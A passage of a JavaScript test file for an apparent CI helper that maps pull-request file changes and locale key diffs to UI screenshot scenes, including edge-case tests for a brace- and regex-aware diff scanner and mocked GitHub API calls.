check(
  'a pure line reorder between different contents is not inert',
  isDesktopBridgeOnlyDiff(WIRING_SWAPPED, WIRING_REORDER),
  false,
);
check(
  'a bridge ternary with web fallback values is not inert',
  isDesktopBridgeOnlyDiff(WIRING_WEB_FALLBACK, WIRING_WEB_FALLBACK_CHANGED),
  false,
);
const WIRING_WRAP_BASE = [
  "import i18next from 'i18next';",
  '',
  'document.documentElement.lang = language;',
].join('\n');
const WIRING_WRAP_HEAD = [
  "import i18next from 'i18next';",
  '',
  'if (desktopBridge.isSupported()) {',
  'document.documentElement.lang = language;',
  '}',
].join('\n');
const WIRING_REORDER_PLUS_BRIDGE_BASE = [
  "import i18next from 'i18next';",
  '',
  'let finalLanguage = language;',
  "finalLanguage = 'zh';",
  'document.documentElement.lang = finalLanguage;',
].join('\n');
const WIRING_REORDER_PLUS_BRIDGE_HEAD = [
  "import i18next from 'i18next';",
  '',
  'let finalLanguage = language;',
  'document.documentElement.lang = finalLanguage;',
  "finalLanguage = 'zh';",
  'void desktopBridge.setLanguage(finalLanguage);',
].join('\n');
const WIRING_BRIDGE_CALL_ARG_SIDE_EFFECT = [
  "import i18next from 'i18next';",
  '',
  "void desktopBridge.setLanguage((window.lang = 'fr'));",
  'document.documentElement.lang = language;',
].join('\n');
const WIRING_BRIDGE_CALL_PLAIN = [
  "import i18next from 'i18next';",
  '',
  'void desktopBridge.setLanguage(language);',
  'document.documentElement.lang = language;',
].join('\n');
const WIRING_PLAIN_CALL_ONLY = [
  "import i18next from 'i18next';",
  '',
  'document.documentElement.lang = language;',
].join('\n');
check(
  'wrapping an unchanged web statement in an added guard is not inert',
  isDesktopBridgeOnlyDiff(WIRING_WRAP_BASE, WIRING_WRAP_HEAD),
  false,
);
check(
  'unwrapping a web statement from a removed guard is not inert',
  isDesktopBridgeOnlyDiff(WIRING_WRAP_HEAD, WIRING_WRAP_BASE),
  false,
);
check(
  'a web reorder mixed with an added bridge call is not inert',
  isDesktopBridgeOnlyDiff(WIRING_REORDER_PLUS_BRIDGE_BASE, WIRING_REORDER_PLUS_BRIDGE_HEAD),
  false,
);
check(
  'a bridge call with an assignment argument is not inert',
  isDesktopBridgeOnlyDiff(WIRING_PLAIN_CALL_ONLY, WIRING_BRIDGE_CALL_ARG_SIDE_EFFECT),
  false,
);
check(
  'adding a plain bridge call beside unchanged web lines is inert',
  isDesktopBridgeOnlyDiff(WIRING_PLAIN_CALL_ONLY, WIRING_BRIDGE_CALL_PLAIN),
  true,
);
const WIRING_GUARD_BASE = [
  "import i18next from 'i18next';",
  '',
  'if (desktopBridge.isSupported()) {',
  '  void desktopBridge.setLanguage(language);',
  '}',
  'document.documentElement.lang = language;',
].join('\n');
const WIRING_GUARD_ABSORB = WIRING_GUARD_BASE.replace(
  '}\ndocument.documentElement.lang = language;',
  'document.documentElement.lang = language;\n}',
);
const WIRING_GUARD_RELEASE = [
  "import i18next from 'i18next';",
  '',
  'if (desktopBridge.isSupported()) {',
  '  void desktopBridge.setLanguage(language);',
  'document.documentElement.lang = language;',
  '}',
].join('\n');
check(
  'moving a closing brace to absorb a web line into the guard is not inert',
  isDesktopBridgeOnlyDiff(WIRING_GUARD_BASE, WIRING_GUARD_ABSORB),
  false,
);
check(
  'moving a closing brace to release a web line from the guard is not inert',
  isDesktopBridgeOnlyDiff(WIRING_GUARD_RELEASE, WIRING_GUARD_BASE),
  false,
);
check(
  'a pre-existing web-wrapping guard left unchanged stays inert',
  isDesktopBridgeOnlyDiff(
    WIRING_GUARD_RELEASE,
    WIRING_GUARD_RELEASE + '\nvoid desktopBridge.setLanguage(language);',
  ),
  true,
);
const WIRING_COMMENT_GUARD_BASE = [
  "import i18next from 'i18next';",
  '',
  'if (desktopBridge.isSupported()) {',
  '  void desktopBridge.setLanguage(language);',
  '  // }',
  '}',
  'document.documentElement.lang = language;',
].join('\n');
const WIRING_COMMENT_GUARD_MOVED = [
  "import i18next from 'i18next';",
  '',
  'if (desktopBridge.isSupported()) {',
  '  void desktopBridge.setLanguage(language);',
  '  // }',
  '  document.documentElement.lang = language;',
  '}',
].join('\n');
const WIRING_STRING_BRACE_BASE = [
  "import i18next from 'i18next';",
  '',
  'if (desktopBridge.isSupported()) {',
  '  void desktopBridge.setLanguage(language);',
  '}',
  "const marker = '}' || fallbackMarker;",
  'document.documentElement.lang = language;',
].join('\n');
const WIRING_STRING_BRACE_MOVED = [
  "import i18next from 'i18next';",
  '',
  'if (desktopBridge.isSupported()) {',
  '  void desktopBridge.setLanguage(language);',
  "  const marker = '}' || fallbackMarker;",
  '  document.documentElement.lang = language;',
  '}',
].join('\n');
check(
  "a brace inside a comment cannot close the guard on the scanner's behalf",
  isDesktopBridgeOnlyDiff(WIRING_COMMENT_GUARD_BASE, WIRING_COMMENT_GUARD_MOVED),
  false,
);
check(
  "a brace inside a string cannot close the guard on the scanner's behalf",
  isDesktopBridgeOnlyDiff(WIRING_STRING_BRACE_BASE, WIRING_STRING_BRACE_MOVED),
  false,
);
const WIRING_REGEX_GUARD_BASE = [
  "import i18next from 'i18next';",
  '',
  'if (desktopBridge.isSupported()) {',
  '  void /[}]/.test(language);',
  '}',
  'document.documentElement.lang = language;',
].join('\n');
const WIRING_REGEX_GUARD_ABSORB = WIRING_REGEX_GUARD_BASE.replace(
  '}\ndocument.documentElement.lang = language;',
  'document.documentElement.lang = language;\n}',
);
check(
  "a brace inside a regex literal cannot close the guard on the scanner's behalf",
  isDesktopBridgeOnlyDiff(WIRING_REGEX_GUARD_BASE, WIRING_REGEX_GUARD_ABSORB),
  false,
);
check(
  'the regex absorption reverses conservatively',
  isDesktopBridgeOnlyDiff(WIRING_REGEX_GUARD_ABSORB, WIRING_REGEX_GUARD_BASE),
  false,
);
const WIRING_AMBIGUOUS_BASE = [
  "import i18next from 'i18next';",
  '',
  'if (desktopBridge.isSupported()) {',
  '  if (language) /[}]/.test(language);',
  '}',
  'document.documentElement.lang = language;',
].join('\n');
const WIRING_AMBIGUOUS_ABSORB = WIRING_AMBIGUOUS_BASE.replace(
  '}\ndocument.documentElement.lang = language;',
  'document.documentElement.lang = language;\n}',
);
check(
  'a slash after a closing paren is ambiguous and stays non-inert',
  isDesktopBridgeOnlyDiff(WIRING_AMBIGUOUS_BASE, WIRING_AMBIGUOUS_ABSORB),
  false,
);
check(
  'the ambiguous absorption reverses conservatively',
  isDesktopBridgeOnlyDiff(WIRING_AMBIGUOUS_ABSORB, WIRING_AMBIGUOUS_BASE),
  false,
);
check(
  'a plain division in the diff keeps the file non-inert',
  isDesktopBridgeOnlyDiff(
    WIRING_BASE,
    WIRING_BASE.replace(
      '  await i18next.changeLanguage(language);',
      '  await i18next.changeLanguage(language);\n  const half = total / 2;',
    ),
  ),
  false,
);
const WIRING_POSTINC_BASE = [
  "import i18next from 'i18next';",
  '',
  'function apply() {',
  '  if (desktopBridge.isSupported()) {',
  '    counter++ / 2;',
  '  }',
  '  document.documentElement.lang = language;',
  '  other++ / 2;',
  '}',
].join('\n');
const WIRING_POSTINC_ABSORB = [
  "import i18next from 'i18next';",
  '',
  'function apply() {',
  '  if (desktopBridge.isSupported()) {',
  '    counter++ / 2;',
  '  document.documentElement.lang = language;',
  '  }',
  '  other++ / 2;',
  '}',
].join('\n');
check(
  'a slash after ++ stays ambiguous and non-inert',
  isDesktopBridgeOnlyDiff(WIRING_POSTINC_BASE, WIRING_POSTINC_ABSORB),
  false,
);
check(
  'the post-increment absorption reverses conservatively',
  isDesktopBridgeOnlyDiff(WIRING_POSTINC_ABSORB, WIRING_POSTINC_BASE),
  false,
);
const WIRING_PROPKEYWORD_BASE = [
  "import i18next from 'i18next';",
  '',
  'function apply() {',
  '  if (desktopBridge.isSupported()) {',
  '    state.return / 2;',
  '  }',
  '  document.documentElement.lang = language;',
  '  other.return / 2;',
  '}',
].join('\n');
const WIRING_PROPKEYWORD_ABSORB = [
  "import i18next from 'i18next';",
  '',
  'function apply() {',
  '  if (desktopBridge.isSupported()) {',
  '    state.return / 2;',
  '  document.documentElement.lang = language;',
  '  }',
  '  other.return / 2;',
  '}',
].join('\n');
check(
  'a keyword-named property keeps the slash ambiguous',
  isDesktopBridgeOnlyDiff(WIRING_PROPKEYWORD_BASE, WIRING_PROPKEYWORD_ABSORB),
  false,
);
check(
  'the property-keyword absorption reverses conservatively',
  isDesktopBridgeOnlyDiff(WIRING_PROPKEYWORD_ABSORB, WIRING_PROPKEYWORD_BASE),
  false,
);
const WIRING_PROPSPACE_BASE = [
  "import i18next from 'i18next';",
  '',
  'function apply() {',
  '  if (desktopBridge.isSupported()) {',
  '    other. return / 2;',
  '  }',
  '  document.documentElement.lang = language;',
  '  other. return / 2;',
  '}',
].join('\n');
const WIRING_PROPSPACE_ABSORB = [
  "import i18next from 'i18next';",
  '',
  'function apply() {',
  '  if (desktopBridge.isSupported()) {',
  '    other. return / 2;',
  '  document.documentElement.lang = language;',
  '  }',
  '  other. return / 2;',
  '}',
].join('\n');
check(
  'whitespace between the dot and a keyword keeps the slash ambiguous',
  isDesktopBridgeOnlyDiff(WIRING_PROPSPACE_BASE, WIRING_PROPSPACE_ABSORB),
  false,
);
check(
  'the dot-whitespace absorption reverses conservatively',
  isDesktopBridgeOnlyDiff(WIRING_PROPSPACE_ABSORB, WIRING_PROPSPACE_BASE),
  false,
);
const WIRING_COMMENTDOT_BASE = [
  'function apply() {',
  '  if (desktopBridge.isSupported()) {',
  '    state. // note',
  '      return/ 2;',
  '  }',
  '  document.documentElement.lang = language;',
  '  other.return/ 2;',
  '}',
].join('\n');
const WIRING_COMMENTDOT_ABSORB = [
  'function apply() {',
  '  if (desktopBridge.isSupported()) {',
  '    state. // note',
  '      return/ 2;',
  '  document.documentElement.lang = language;',
  '  }',
  '  other.return/ 2;',
  '}',
].join('\n');
check(
  'a line comment before the keyword keeps the property slash ambiguous',
  isDesktopBridgeOnlyDiff(WIRING_COMMENTDOT_BASE, WIRING_COMMENTDOT_ABSORB),
  false,
);
check(
  'the comment-property absorption reverses conservatively',
  isDesktopBridgeOnlyDiff(WIRING_COMMENTDOT_ABSORB, WIRING_COMMENTDOT_BASE),
  false,
);
const WIRING_PAREN_DIV_BASE = [
  'function apply(language: string) {',
  '  const counter = 2, other = 2;',
  '  if (desktopBridge.isSupported()) {',
  '    void (counter / 2);',
  '  }',
  '  document.documentElement.lang = language;',
  '  void (other / 2);',
  '}',
].join('\n');
const WIRING_PAREN_DIV_ABSORB = [
  'function apply(language: string) {',
  '  const counter = 2, other = 2;',
  '  if (desktopBridge.isSupported()) {',
  '    void (counter / 2);',
  '  document.documentElement.lang = language;',
  '  }',
  '  void (other / 2);',
  '}',
].join('\n');
check(
  'a division after an identifier scans code braces normally',
  isDesktopBridgeOnlyDiff(WIRING_PAREN_DIV_BASE, WIRING_PAREN_DIV_ABSORB),
  false,
);
check(
  'the identifier-division absorption reverses conservatively',
  isDesktopBridgeOnlyDiff(WIRING_PAREN_DIV_ABSORB, WIRING_PAREN_DIV_BASE),
  false,
);
const WIRING_DIV_BRIDGE_BASE = [
  'function apply() {',
  '  if (desktopBridge.isSupported()) {',
  '    void desktopBridge.setLanguage(language);',
  '    const half = total / 2;',
  '  }',
  '  document.documentElement.lang = language;',
  '}',
].join('\n');
const WIRING_DIV_BRIDGE_HEAD = [
  'function apply() {',
  '  if (desktopBridge.isSupported()) {',
  '    void desktopBridge.setLanguage(language);',
  '    const half = total / 2;',
  '    void desktopBridge.setLanguage(fallback);',
  '  }',
  '  document.documentElement.lang = language;',
  '}',
].join('\n');
check(
  'a pure bridge diff containing a plain division stays inert',
  isDesktopBridgeOnlyDiff(WIRING_DIV_BRIDGE_BASE, WIRING_DIV_BRIDGE_HEAD),
  true,
);

// 7. classifyLocaleKeys — key-level mapping within a namespace
check(
  'app plugin settings key carries its dialog variants',
  classifyLocaleKeys('app', ['pluginSettingsPanel']),
  [
    'settings-plugins',
    'settings-plugins-marketplace',
    'settings-plugins-sources',
    'settings-plugins-icon-picker',
  ],
);
check('app data panel key maps to data scene', classifyLocaleKeys('app', ['dataManagementPanel']), [
  'settings-data',
]);
check('app theme key maps to appearance scene', classifyLocaleKeys('app', ['themeSettingsCard']), [
  'settings-appearance',
]);
check(
  'app general panel key spans general and appearance',
  classifyLocaleKeys('app', ['generalPanel']),
  ['settings-general', 'settings-appearance'],
);
check(
  'app menu panel key spans menu and appearance',
  classifyLocaleKeys('app', ['menuManagementPanel']),
  ['settings-menu', 'settings-appearance'],
);
check(
  'app category utils key spans repositories and category tab',
  classifyLocaleKeys('app', ['categoryUtils']),
  ['repositories', 'settings-category'],
);
check(
  'app asset filter key spans releases and its filter modal variant',
  classifyLocaleKeys('app', ['assetFilterManager']),
  ['releases', 'releases-filter-modal'],
);
check(
  'app plugin page viewer key spans repositories and plugins settings',
  classifyLocaleKeys('app', ['pluginPageViewer']),
  ['repositories', 'settings-plugins'],
);
check('app shell key maps to the settings view', classifyLocaleKeys('app', ['settingsPanel']), [
  'settings',
]);
check('app header key maps to single representative scene', classifyLocaleKeys('app', ['header']), [
  'repositories-light',
]);
check('app markdown keys span their consumers', classifyLocaleKeys('app', ['markdownRenderer']), [
  'repositories',
  'releases',
  'discovery',
]);
check('unknown app key escalates to global', classifyLocaleKeys('app', ['somethingBrandNew']), [
  'global',
]);
check(
  'mixed known and unknown app keys escalate to global',
  classifyLocaleKeys('app', ['dataManagementPanel', 'somethingBrandNew']),
  ['settings-data', 'global'],
);
check(
  'several app keys union their scenes',
  classifyLocaleKeys('app', ['pluginSettingsPanel', 'generalPanel']),
  [
    'settings-plugins',
    'settings-plugins-marketplace',
    'settings-plugins-sources',
    'settings-plugins-icon-picker',
    'settings-general',
    'settings-appearance',
  ],
);
check('settings hook key maps to its tab', classifyLocaleKeys('settings', ['useMcpActions']), [
  'settings-mcp',
]);
check(
  'star sync hook key spans its tab and repositories',
  classifyLocaleKeys('settings', ['useStarSyncActions']),
  ['settings-star-sync', 'repositories'],
);
check(
  'unknown settings key escalates to the settings view',
  classifyLocaleKeys('settings', ['futureHook']),
  ['repositories', 'settings'],
);
check(
  'unknown releases key covers every consumer view',
  classifyLocaleKeys('releases', ['brandNewKey']),
  ['releases', 'repositories', 'forks', 'discovery'],
);
check('releaseCard key maps to releases', classifyLocaleKeys('releases', ['releaseCard']), [
  'releases',
]);
check('releaseTimeline key maps to releases', classifyLocaleKeys('releases', ['releaseTimeline']), [
  'releases',
]);
check(
  'unknown repositories key covers appearance consumers',
  classifyLocaleKeys('repositories', ['futureKey']),
  ['repositories', 'settings-appearance'],
);
check(
  'unknown plugins key covers discovery consumers',
  classifyLocaleKeys('plugins', ['futureKey']),
  ['repositories', 'settings-plugins', 'discovery'],
);
check(
  'plugins telegram key maps to discovery',
  classifyLocaleKeys('plugins', ['telegramMessageModal']),
  ['discovery'],
);
check(
  'plugins action key maps to repositories and plugins settings',
  classifyLocaleKeys('plugins', ['applyPluginActionResult']),
  ['repositories', 'settings-plugins'],
);
check(
  'chat repository chat sheet key maps only to its sheet variant',
  classifyLocaleKeys('chat', ['repositoryChatSheet']),
  ['repositories-chat-sheet'],
);
check(
  'chat global history sheet key maps only to its sheet variant',
  classifyLocaleKeys('chat', ['globalChatHistorySheet']),
  ['repositories-chat-history-sheet'],
);
check(
  'namespace without table falls back to its scope',
  classifyLocaleKeys('gists', ['gistViewAnything']),
  ['gists'],
);
check('common namespace falls back to global', classifyLocaleKeys('common', ['anything']), [
  'global',
]);
check(
  'releases fork keys map to forks',
  classifyLocaleKeys('releases', ['forkCard', 'forkTimeline']),
  ['forks'],
);
check(
  'releases subscription key maps to discovery',
  classifyLocaleKeys('releases', ['subscriptionRepoCard']),
  ['discovery'],
);
check(
  'release sheet key maps only to both sheet variants',
  classifyLocaleKeys('releases', ['repositoryReleaseSheet']),
  ['repositories-release-sheet', 'repositories-release-sheet-notes'],
);
check(
  'repositories card-action hook key maps to repositories',
  classifyLocaleKeys('repositories', ['useRepositoryCardActions']),
  ['repositories'],
);
check(
  'repositories card key spans repositories and appearance',
  classifyLocaleKeys('repositories', ['repositoryCard']),
  ['repositories', 'settings-appearance'],
);
check(
  'repositories keys outside the table use the namespace fallback',
  classifyLocaleKeys('repositories', ['brandNewKey']),
  ['repositories', 'settings-appearance'],
);
check(
  'common fork timeline key maps to forks',
  classifyLocaleKeys('common', ['useForkTimelineActions']),
  ['forks'],
);

// 8. classifyLocaleFile — key diff available, empty, or unavailable
check(
  'locale file with key diff maps precisely',
  classifyLocaleFile('src/locales/zh/app.json', ['pluginSettingsPanel']),
  [
    'settings-plugins',
    'settings-plugins-marketplace',
    'settings-plugins-sources',
    'settings-plugins-icon-picker',
  ],
);
check(
  'locale file whose keys did not change maps to nothing',
  classifyLocaleFile('src/locales/zh/app.json', []),
  [],
);
check(
  'locale file without key diff uses namespace fallback',
  classifyLocaleFile('src/locales/zh/app.json'),
  ['global'],
);
check(
  'gists locale with unknown keys stays in gists',
  classifyLocaleFile('src/locales/zh/gists.json', ['newKey']),
  ['gists'],
);
check(
  'non-locale path classifies to nothing',
  classifyLocaleFile('src/components/GistView.tsx'),
  [],
);

// 9. diffTopLevelKeys
check(
  'detects added and changed keys',
  diffTopLevelKeys(
    JSON.stringify({ a: 1, b: { x: 1 } }),
    JSON.stringify({ a: 1, b: { x: 2 }, c: 3 }),
  ),
  ['b', 'c'],
);
check(
  'detects removed keys',
  diffTopLevelKeys(JSON.stringify({ a: 1, gone: 2 }), JSON.stringify({ a: 1 })),
  ['gone'],
);
check('formatting-only change yields no keys', diffTopLevelKeys('{\n  "a": 1\n}', '{"a":1}'), []);
check('invalid json is treated conservatively', diffTopLevelKeys('not json', '{"a":1}'), ['a']);

// 10. mapPathsToScenes — precision and expansion
check('empty paths produces empty scenes', mapPathsToScenes([]), []);
check(
  'pure documentation produces empty scenes',
  mapPathsToScenes(['README.md', 'docs/plugins/v1-development.md']),
  [],
);
check(
  'pure tests produces empty scenes',
  mapPathsToScenes(['src/services/logger.test.ts', 'src/components/GistView.test.tsx']),
  [],
);
check(
  'pure backend service produces empty scenes',
  mapPathsToScenes([
    'src/services/logger.ts',
    'src/store/persistence/shardStorage.ts',
    'src/utils/lanAddress.ts',
  ]),
  [],
);

check('gists change maps only to gists', mapPathsToScenes(['src/components/GistView.tsx']), [
  'gists',
]);

check(
  'gists change with tests and docs still maps only to gists',
  mapPathsToScenes([
    'src/components/GistView.tsx',
    'src/components/GistView.test.tsx',
    'README.md',
  ]),
  ['gists'],
);

check(
  'releases change maps only to releases',
  mapPathsToScenes(['src/components/ReleaseTimeline.tsx', 'src/components/AssetFilterManager.tsx']),
  ['releases'],
);

check('forks change maps only to forks', mapPathsToScenes(['src/components/ForkTimeline.tsx']), [
  'forks',
]);

check(
  'discovery change maps only to discovery',
  mapPathsToScenes(['src/components/DiscoveryView.tsx', 'src/locales/zh/discovery.json']),
  ['discovery'],
);

check(
  'one settings panel maps to one tab scene',
  mapPathsToScenes(['src/components/settings/DataManagementPanel.tsx']),
  ['settings-data'],
);

check(
  'two settings panels map to their two tab scenes',
  mapPathsToScenes([
    'src/components/settings/AIConfigPanel.tsx',
    'src/components/settings/NetworkPanel.tsx',
  ]),
  ['settings-ai', 'settings-network', 'settings-ai-config-form'],
);

check(
  'settings shell maps to every settings tab',
  mapPathsToScenes(['src/components/SettingsPanel.tsx']),
  [...SETTINGS_TABS.map((t) => t.scene)],
);

check(
  'repositories change maps to repositories-light and repositories-dark',
  mapPathsToScenes(['src/components/RepositoryList.tsx']),
  ['repositories-light', 'repositories-dark'],
);

check(
  'plugin ui change maps only to that plugin',
  mapPathsToScenes(['examples/plugins/repo-custom-fields/ui/index.js']),
  ['plugin:repo-custom-fields'],
);

check(
  'plugin ui change with worker and readme still maps to its own scene',
  mapPathsToScenes([
    'examples/plugins/repo-custom-fields/ui/style.css',
    'examples/plugins/markdown-exporter/worker.js',
    'examples/plugins/repo-custom-fields/README.md',
  ]),
  ['plugin:repo-custom-fields'],
);

check(
  'new plugin addition maps to its pages plus plugins settings',
  mapPathsToScenes([
    'examples/plugins/brand-new-plugin/manifest.json',
    'examples/plugins/brand-new-plugin/ui/index.html',
  ]),
  ['settings-plugins', 'plugin:brand-new-plugin'],
);

check(
  'plugin host change maps to repositories and plugins settings',
  mapPathsToScenes(['src/components/PluginPageModal.tsx']),
  ['repositories-light', 'repositories-dark', 'settings-plugins'],
);

check(
  'multiple views touched maps to the union of their scenes',
  mapPathsToScenes(['src/components/GistView.tsx', 'src/components/ReleaseTimeline.tsx']),
  ['gists', 'releases'],
);

check(
  'header-only change maps to single representative scene',
  mapPathsToScenes(['src/components/Header.tsx']),
  ['repositories-light'],
);

check(
  'workspace page header-only change maps to single representative scene',
  mapPathsToScenes(['src/components/WorkspacePageHeader.tsx']),
  ['repositories-light'],
);

check('global UI change maps to ALL_SCENES', mapPathsToScenes(['src/App.tsx']), ALL_SCENES);

check(
  'view change combined with global UI maps to ALL_SCENES plus login',
  mapPathsToScenes(['src/components/GistView.tsx', 'src/index.css']),
  [...ALL_SCENES, 'login'],
);

check(
  'global change still includes plugin specs from the same diff',
  mapPathsToScenes(['src/App.tsx', 'examples/plugins/repo-insights/ui/index.html']),
  [...ALL_SCENES, 'plugin:repo-insights'],
);

check(
  'PR 575 commit 8f2fbc18 (with Modal.tsx) follows the concrete components',
  mapPathsToScenes([
    'examples/plugins/repo-custom-fields/README.md',
    'examples/plugins/repo-custom-fields/manifest.json',
    'examples/plugins/repo-custom-fields/ui/index.js',
    'examples/plugins/repo-custom-fields/ui/style.css',
    'src/components/Modal.tsx',
    'src/components/PluginPageModal.test.tsx',
    'src/components/PluginPageModal.tsx',
  ]),
  ['repositories-light', 'repositories-dark', 'settings-plugins', 'plugin:repo-custom-fields'],
);

check(
  'PR 575 commit cfd97a2d (docs only) maps to empty scenes',
  mapPathsToScenes([
    'docs/plugins/v1-development.md',
    'examples/plugins/repo-custom-fields/README.md',
  ]),
  [],
);

// 11. mapPathsToScenes — deferred state containers
check(
  'state-only diff falls back to all scenes',
  mapPathsToScenes(['src/store/slices/preferenceSlice.ts']),
  ALL_SCENES,
);

check(
  'state diff alongside components follows the components',
  mapPathsToScenes([
    'src/store/slices/preferenceSlice.ts',
    'src/components/settings/PluginSettingsPanel.tsx',
  ]),
  ['settings-plugins'],
);

check(
  'state diff alongside view components follows the views',
  mapPathsToScenes(['src/store/schema.ts', 'src/components/RepositoryCard.tsx']),
  ['repositories-light', 'repositories-dark'],
);

check(
  'deferred plus plugin spec escalates to global so no page is missed',
  mapPathsToScenes(['src/store/initialState.ts', 'examples/plugins/repo-info-card/ui/index.html']),
  [...ALL_SCENES, 'plugin:repo-info-card'],
);

check(
  'global i18n diff keeps plugin specs from the same diff',
  mapPathsToScenes(['src/i18n/useT.ts', 'examples/plugins/repo-insights/ui/index.html']),
  [...ALL_SCENES, 'login', 'plugin:repo-insights'],
);

check(
  'global i18n diff keeps plugin manifest specs',
  mapPathsToScenes(['src/i18n/useT.ts', 'examples/plugins/repo-info-card/manifest.json']),
  [...ALL_SCENES, 'login', 'plugin:repo-info-card'],
);

// 12. mapPathsToScenes — locale key-level diffing
check(
  'locale key diff maps only the affected settings tab',
  mapPathsToScenes(['src/locales/zh/app.json'], {
    'src/locales/zh/app.json': ['pluginSettingsPanel'],
  }),
  [
    'settings-plugins',
    'settings-plugins-icon-picker',
    'settings-plugins-marketplace',
    'settings-plugins-sources',
  ],
);

check(
  'locale file with no visible key change maps to nothing',
  mapPathsToScenes(['src/locales/zh/app.json'], { 'src/locales/zh/app.json': [] }),
  [],
);

check(
  'locale key diff for header key maps to single representative scene',
  mapPathsToScenes(['src/locales/zh/app.json'], { 'src/locales/zh/app.json': ['header'] }),
  ['repositories-light'],
);

check(
  'locale key diff for unknown global keys still expands to all scenes',
  mapPathsToScenes(['src/locales/zh/app.json'], {
    'src/locales/zh/app.json': ['unknownGlobalKey'],
  }),
  ALL_SCENES,
);

check(
  'locale file without a key diff stays conservative',
  mapPathsToScenes(['src/locales/zh/app.json'], {}),
  ALL_SCENES,
);

check(
  'view locale key diffs stay in their view',
  mapPathsToScenes(['src/locales/zh/gists.json'], { 'src/locales/zh/gists.json': ['brandNewKey'] }),
  ['gists'],
);

check(
  'plugins locale keys map telegram to discovery only',
  mapPathsToScenes(['src/locales/zh/plugins.json'], {
    'src/locales/zh/plugins.json': ['telegramMessageModal'],
  }),
  ['discovery'],
);

check(
  'PR 577 zh/app.json icon-picker keys map to the plugins settings tab',
  mapPathsToScenes(['src/locales/zh/app.json'], {
    'src/locales/zh/app.json': ['pluginSettingsPanel'],
  }),
  [
    'settings-plugins',
    'settings-plugins-icon-picker',
    'settings-plugins-marketplace',
    'settings-plugins-sources',
  ],
);

// 13. mapPathsToScenes — the full PR 577 file list (simulated audit case)
const pr577Files = [
  'eslint.config.js',
  'src/components/BulkActionToolbar.tsx',
  'src/components/RepositoryCard.test.tsx',
  'src/components/RepositoryCard.tsx',
  'src/components/settings/DataManagementPanel.tsx',
  'src/components/settings/PluginIconPickerDialog.test.tsx',
  'src/components/settings/PluginIconPickerDialog.tsx',
  'src/components/settings/PluginSettingsPanel.tsx',
  'src/components/settings/RepositoryCardActionsSettings.test.tsx',
  'src/components/settings/RepositoryCardActionsSettings.tsx',
  'src/hooks/useDialog.tsx',
  'src/locales/de/app.json',
  'src/locales/de/repositories.json',
  'src/locales/en/app.json',
  'src/locales/en/repositories.json',
  'src/locales/es/app.json',
  'src/locales/es/repositories.json',
  'src/locales/fr/app.json',
  'src/locales/fr/repositories.json',
  'src/locales/ja/app.json',
  'src/locales/ja/repositories.json',
  'src/locales/ko/app.json',
  'src/locales/ko/repositories.json',
  'src/locales/pt-BR/app.json',
  'src/locales/pt-BR/repositories.json',
  'src/locales/ru/app.json',
  'src/locales/ru/repositories.json',
  'src/locales/zh-TW/app.json',
  'src/locales/zh-TW/repositories.json',
  'src/locales/zh/app.json',
  'src/locales/zh/repositories.json',
  'src/plugins/PluginIcon.tsx',
  'src/plugins/applyPluginActionResult.ts',
  'src/plugins/pluginIcons.test.tsx',
  'src/plugins/pluginIcons.ts',
  'src/store/initialState.ts',
  'src/store/normalizers/persistedState.ts',
  'src/store/persistence/options.ts',
  'src/store/schema.ts',
  'src/store/slices/preferenceSlice.ts',
  'src/store/types.ts',
  'src/types/index.ts',
  'src/types/repositoryCardActions.ts',
  'src/utils/repositoryCardActions.ts',
];
const pr577LocaleKeys = Object.fromEntries(
  pr577Files
    .filter((p) => p.endsWith('/app.json') || p.endsWith('/repositories.json'))
    .map((p) => [p, p.endsWith('/app.json') ? ['pluginSettingsPanel'] : ['repositoryCardActions']]),
);
check(
  'PR 577 full diff maps to exactly the changed pages',
  mapPathsToScenes(pr577Files, pr577LocaleKeys),
  [
    'repositories-light',
    'repositories-dark',
    'settings-appearance',
    'settings-data',
    'settings-plugins',
    'settings-plugins-icon-picker',
    'settings-plugins-marketplace',
    'settings-plugins-sources',
  ],
);

check('PR 577 diff without locale key diffs stays conservative', mapPathsToScenes(pr577Files), [
  ...ALL_SCENES,
  'settings-plugins-icon-picker',
]);

// 14. collectChangedPaths request selection tests (synchronize vs opened)
const beforeSha = '1111111111111111111111111111111111111111';
const headSha = '2222222222222222222222222222222222222222';

// Scenario A: PR has older UI commits, but the new push diff is docs only
const mockGhSyncDocsOnly = (args) => {
  const url = args[1];
  if (url.startsWith(`repos/owner/repo/compare/${beforeSha}...${headSha}`)) {
    return 'README.md\n';
  }
  if (url.startsWith('repos/owner/repo/pulls/123/files')) {
    // If PR files were incorrectly called instead of compare, it would return the older UI commit
    return 'src/components/GistView.tsx\nREADME.md\n';
  }
  return '';
};

const syncDocsPaths = collectChangedPaths({
  repo: 'owner/repo',
  pr: 123,
  action: 'synchronize',
  beforeSha,
  headSha,
  executor: mockGhSyncDocsOnly,
});
check('synchronize selects push diff instead of cumulative PR files', syncDocsPaths, ['README.md']);
check('synchronize with docs-only push yields no UI scenes', mapPathsToScenes(syncDocsPaths), []);

// Scenario B: PR opened event uses full PR file listing
const mockGhOpened = (args) => {
  const url = args[1];
  if (url.includes('length')) return '2';
  if (url.startsWith('repos/owner/repo/pulls/123/files')) {
    return 'src/components/GistView.tsx\nREADME.md\n';
  }
  return '';
};

const openedPaths = collectChangedPaths({
  repo: 'owner/repo',
  pr: 123,
  action: 'opened',
  beforeSha: '',
  headSha,
  executor: mockGhOpened,
});
check('opened event selects PR file list', openedPaths, [
  'src/components/GistView.tsx',
  'README.md',
]);
check('opened event maps to relevant scene', mapPathsToScenes(openedPaths), ['gists']);

// Scenario C: synchronize push diff touching repoSearch UI helper
const mockGhSyncRepoSearch = (args) => {
  const url = args[1];
  if (url.startsWith(`repos/owner/repo/compare/${beforeSha}...${headSha}`)) {
    return 'src/utils/repoSearch.ts\n';
  }
  return '';
};

const syncRepoSearchPaths = collectChangedPaths({
  repo: 'owner/repo',
  pr: 123,
  action: 'synchronize',
  beforeSha,
  headSha,
  executor: mockGhSyncRepoSearch,
});
check(
  'synchronize with repoSearch change maps to repositories scenes',
  mapPathsToScenes(syncRepoSearchPaths),
  ['repositories-light', 'repositories-dark'],
);

// Scenario D: synchronize push where compare diverged (force push)
const mockGhSyncDiverged = (args) => {
  const url = args[1];
  if (url.startsWith(`repos/owner/repo/compare/${beforeSha}...${headSha}`)) {
    return JSON.stringify({ status: 'diverged', files: [] });
  }
  return '';
};
const syncDivergedPaths = collectChangedPaths({
  repo: 'owner/repo',
  pr: 123,
  action: 'synchronize',
  beforeSha,
  headSha,
  executor: mockGhSyncDiverged,
});
check(
  'synchronize with diverged compare triggers all scenes',
  mapPathsToScenes(syncDivergedPaths),
  ALL_SCENES,
);

// Scenario D2: synchronize push where compare status is behind (rewind)
